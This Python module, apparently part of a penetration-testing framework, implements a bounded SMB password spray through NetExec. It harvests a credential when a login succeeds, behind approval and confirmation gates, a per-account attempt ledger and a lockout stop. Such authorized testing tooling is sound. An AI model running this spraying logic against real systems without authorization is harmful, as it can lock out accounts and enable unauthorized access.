"""One bounded, explicitly approved SMB password spray with private inputs.

The output directory is an engagement: each account gets at most one attempt in
that directory, even after a crash or a later identity rescan. Success becomes a
credential only after a fresh SMB authentication in a separate NetExec profile.
"""
from __future__ import annotations

import fcntl
import json
import os
import re
import stat
import tempfile
import time
from pathlib import Path

from .. import proof, states
from ..credential_store import CredentialStore
from ..identity import CredentialScopeError, resolve_credential
from ..predicates import strip_ansi
from ..recommend import ParamSpec, values
from .base import (CAP_PASSWORD, Capability, ExecutorContext, SecretReveal,
                   StepRecord, ValidationExecutor)


_ACCOUNT = re.compile(r"[A-Za-z0-9_.-]{1,20}\$?\Z")
_SUCCESS = re.compile(
    r"(?im)^\s*SMB\s+\S+\s+445\s+\S+\s+\[\+\]\s+"
    r"(?P<realm>[\w.-]+)\\(?P<account>[\w.$-]+):")
_LOCKOUT = re.compile(r"(?i)STATUS_ACCOUNT_LOCKED_OUT|account (?:is )?locked out")


def _private_file(path: Path, *, limit: int) -> str:
    """Read a small owner-only regular file without following symlinks."""
    flags = os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0)
    fd = os.open(path, flags)
    try:
        info = os.fstat(fd)
        if (not stat.S_ISREG(info.st_mode) or info.st_uid != os.geteuid()
                or info.st_mode & 0o077 or info.st_size > limit):
            raise ValueError("invalid_private_input")
        data = os.read(fd, limit + 1)
        if len(data) > limit:
            raise ValueError("invalid_private_input")
        return data.decode("utf-8")
    finally:
        os.close(fd)


def _selector_inputs(ctx: ExecutorContext, selector: str,
                     accounts: str) -> tuple[list[str], str]:
    """Resolve one canonical password material without publishing its value.

    A selector is a public inventory reference; the password remains inside the
    trusted executor.  An empty account list intentionally sprays only the
    selected credential's principal, which is the safest useful default.
    """
    try:
        entry = resolve_credential(CredentialStore.from_config(ctx.config), selector)
    except CredentialScopeError as exc:
        raise ValueError("invalid_canonical_input") from exc
    if entry.get("secret_type") != "password":
        raise ValueError("invalid_canonical_input")
    selected = [name.strip() for name in accounts.split(",") if name.strip()]
    if not selected:
        principal = str(entry.get("principal") or "")
        selected = [principal.rsplit("\\", 1)[-1].split("@", 1)[0]]
    return selected, str(entry["value"])


def _inputs(ctx: ExecutorContext, params) -> tuple[list[str], str]:
    public = values(params)
    selector = str(public.get("spray_credential") or "").strip()
    if selector:
        users, password = _selector_inputs(
            ctx, selector, str(public.get("spray_accounts") or ""))
    else:
        users_file = ctx.config.spray_users_file
        password_file = ctx.config.spray_password_file
        if users_file is None or password_file is None:
            raise ValueError("missing_private_input")
        raw_users = _private_file(users_file, limit=2048)
        users = [name.strip() for name in raw_users.splitlines() if name.strip()]
        password = _private_file(password_file, limit=1024).rstrip("\r\n")
    if (not 1 <= len(users) <= 25 or len(set(name.casefold() for name in users)) != len(users)
            or any(not _ACCOUNT.fullmatch(name) for name in users)
            or not password or "\n" in password or "\r" in password or "\x00" in password):
        raise ValueError("invalid_private_input")
    return users, password


def _authenticated(output: str, domain: str, netbios: str, user: str) -> bool:
    return any(m["account"].casefold() == user.casefold()
               and m["realm"].casefold() in {domain.casefold(), netbios.casefold()}
               for m in _SUCCESS.finditer(strip_ansi(output)))


def _login(ctx: ExecutorContext, host: str, user: str, password: str, output_dir: Path):
    """Give NetExec a private snapshot, never the mutable operator file."""
    with tempfile.TemporaryDirectory(prefix=".nxc-spray-", dir=output_dir) as work:
        secret = Path(work) / "candidate"
        fd = os.open(secret, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(password + "\n")
        argv = ["nxc", "smb", host, "-d", ctx.config.domain, "-u", user,
                "-p", str(secret)]
        profile = str(Path(work) / "profile")
        Path(profile).mkdir(mode=0o700)
        return ctx.runner.run(argv, env={**ctx.env, "NXC_PATH": profile},
                              timeout=ctx.config.tool_timeout_s)


class PasswordSprayExecutor(ValidationExecutor):
    technique = "PASSWORD-SPRAY"
    technique_class = "credential_access"
    terminal_kind = "authn_success"
    destructive = True  # failed logins can lock accounts
    mutating = False
    verified_recipe = True  # owned lab: CLI spray, fresh profile, and separate SMB login
    recovers_credentials = True
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_LOOTED_CREDS})
    recipe_ref = ("One candidate password from a private file, at most 25 named "
                  "accounts, one attempt per account per output directory; fresh SMB "
                  "authentication confirms a recovered identity")

    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        return [
            ParamSpec(name="target_host", kind="target_host",
                      description="In-scope domain controller used for SMB authentication.",
                      recommended=finding.host or ctx.config.dc_ip,
                      rationale="Use the selected domain controller."),
            ParamSpec(
                name="spray_credential", kind="credential_selector", required=False,
                recommended="",
                description=("Canonical selector for the one candidate password. "
                             "The secret is resolved only inside the executor."),
                rationale=("Use the shared credential inventory on web, CLI, and TUI; "
                           "legacy owner-only input files remain supported."),
                credential_types=("password",),
            ),
            ParamSpec(
                name="spray_accounts", kind="free", required=False, recommended="",
                description=("Optional comma-separated account names (maximum 25). "
                             "Blank uses only the selected credential's account."),
                rationale="Keep the bounded account set explicit and non-secret.",
            ),
        ]

    def target_identity(self, ctx, finding, params) -> dict:
        return ctx.config.resolve_target_identity(values(params)["target_host"])

    def steps_preview(self, ctx, finding, params) -> list[str]:
        return ["Approve a bounded, one-password SMB spray (account lockout risk)",
                "Try each account once; stop on lockout or first positive login",
                "Freshly reauthenticate the account before producing a credential"]

    def execute(self, ctx: ExecutorContext, finding, params) -> dict:
        host = values(params)["target_host"]
        gate = {"classifier": "not_required", "op": None}
        artifact = {"steps": [], "gate": gate,
                    "mutation": {"applied": False,
                                 "rollback": {"performed": False, "method": None,
                                              "verified": True}},
                    "terminal_fact": None, "complete": False, "errors": [], "_reveal": []}
        try:
            users, password = _inputs(ctx, params)
        except (OSError, UnicodeError, ValueError):
            artifact["errors"].append("invalid_private_spray_inputs")
            return artifact
        detail = {"target_host": host, "account_count": len(users), "attempts_per_account": 1}
        verdict = ctx.authorizer.authorize("password_spray", detail)
        if verdict == "denied":
            gate.update(classifier="denied", op="password_spray")
            artifact["errors"].append("gate_denied:password_spray")
            return artifact
        if verdict == "approved":
            gate.update(classifier="approved", op="password_spray")
        if not ctx.destructive_confirmer.confirm("password_spray", detail):
            artifact["errors"].append("destructive_confirmation_denied")
            return artifact

        output_dir = Path(ctx.output_dir)
        output_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
        ledger_path = output_dir / ".password-spray-attempts.jsonl"
        flags = os.O_RDWR | os.O_CREAT | getattr(os, "O_NOFOLLOW", 0)
        try:
            fd = os.open(ledger_path, flags, 0o600)
        except OSError:
            artifact["errors"].append("attempt_ledger_unavailable")
            return artifact
        try:
            with os.fdopen(fd, "r+", encoding="utf-8") as ledger:
                fcntl.flock(ledger, fcntl.LOCK_EX)
                info = os.fstat(ledger.fileno())
                if (not stat.S_ISREG(info.st_mode) or info.st_uid != os.geteuid()
                        or info.st_mode & 0o077):
                    artifact["errors"].append("attempt_ledger_unavailable")
                    return artifact
                try:
                    prior = set()
                    for line in ledger:
                        if not line.strip():
                            continue
                        row = json.loads(line)
                        if (not isinstance(row, list) or len(row) != 2
                                or not all(isinstance(x, str) for x in row)):
                            raise ValueError("invalid ledger")
                        prior.add(tuple(row))
                except (ValueError, TypeError, json.JSONDecodeError):
                    artifact["errors"].append("attempt_ledger_invalid")
                    return artifact
                for index, user in enumerate(users):
                    key = (ctx.config.domain.casefold(), user.casefold())
                    if key in prior:
                        continue
                    # Commit before the network attempt. A crash can skip an
                    # account, but cannot silently attempt it again.
                    ledger.seek(0, os.SEEK_END)
                    ledger.write(json.dumps(key) + "\n")
                    ledger.flush()
                    os.fsync(ledger.fileno())
                    prior.add(key)
                    result = _login(ctx, host, user, password, output_dir)
                    output = (result.stdout or "") + "\n" + (result.stderr or "")
                    if _LOCKOUT.search(output):
                        artifact["errors"].append("account_lockout_observed")
                        break
                    if result.error or result.timed_out or result.returncode is None:
                        artifact["errors"].append("spray_tool_unavailable")
                        break
                    found = (result.returncode == 0 and
                             _authenticated(output, ctx.config.domain, ctx.config.netbios, user))
                    artifact["steps"].append(StepRecord(name="bounded_login_attempt", ok=found).as_step())
                    if found:
                        fresh = _login(ctx, host, user, password, output_dir)
                        confirmed = (fresh.returncode == 0 and not fresh.error and not fresh.timed_out
                                     and _authenticated((fresh.stdout or "") + "\n" + (fresh.stderr or ""),
                                                        ctx.config.domain, ctx.config.netbios, user))
                        artifact["steps"].append(StepRecord(name="fresh_smb_reauthentication",
                                                            ok=confirmed).as_step())
                        if confirmed:
                            principal = f"{ctx.config.domain}\\{user}"
                            artifact["_reveal"] = [SecretReveal(self.technique, "password",
                                                                 principal, password)]
                            artifact["terminal_fact"] = proof.build_terminal_fact(
                                self.terminal_kind, ok=True, impersonated=principal,
                                predicate="fresh SMB authentication with recovered credential",
                                proof_token=proof.proof_token(self.technique, principal, host,
                                                              "fresh_authn_success"))
                            artifact["complete"] = True
                        else:
                            artifact["errors"].append("fresh_reauthentication_failed")
                        break
                    if index + 1 < len(users):
                        time.sleep(2)
        except OSError:
            artifact["errors"].append("attempt_ledger_unavailable")
        if not artifact["complete"] and not artifact["errors"]:
            artifact["errors"].append("no_confirmed_login")
        return artifact

    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def produced(self, ctx, finding, params, artifact) -> list[Capability]:
        credentials = super().produced(ctx, finding, params, artifact)
        return [Capability(state=states.S_LOOTED_CREDS, channel=CAP_PASSWORD,
                           value=credential.value, principal=credential.principal,
                           domain=credential.domain, source_technique=self.technique)
                for credential in credentials if credential.auth_usable] + credentials
